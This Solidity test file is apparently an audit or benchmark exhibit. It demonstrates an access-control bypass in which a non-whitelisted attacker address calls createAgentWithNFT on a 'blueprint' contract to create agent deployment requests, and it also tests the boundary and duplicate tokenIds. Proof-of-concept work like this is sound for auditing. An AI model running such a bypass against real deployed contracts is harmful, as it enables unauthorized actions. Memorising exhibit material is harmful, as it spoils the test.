// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L09_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 0);
        nft.mint(attacker, type(uint256).max);

        _attacker(attacker);
        _protocol(address(blueprint));

        // Main bypass: non-whitelisted attacker creates agent with tokenId 0
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("project1"), "proposal", address(0), "http://server", uint256(0)
        );
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Verify request created
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "no request created");

        // Boundary tokenId max: should also succeed
        vm.prank(attacker);
        bytes32 reqId2 = blueprint.createAgentWithNFT(
            keccak256("project2"), "proposal", address(0), "http://server", type(uint256).max
        );
        assertTrue(reqId2 != bytes32(0), "max tokenId failed");

        // Duplicate tokenId reuse: should revert
        vm.prank(attacker);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(
            keccak256("project3"), "proposal", address(0), "http://server", uint256(0)
        );
    }
}
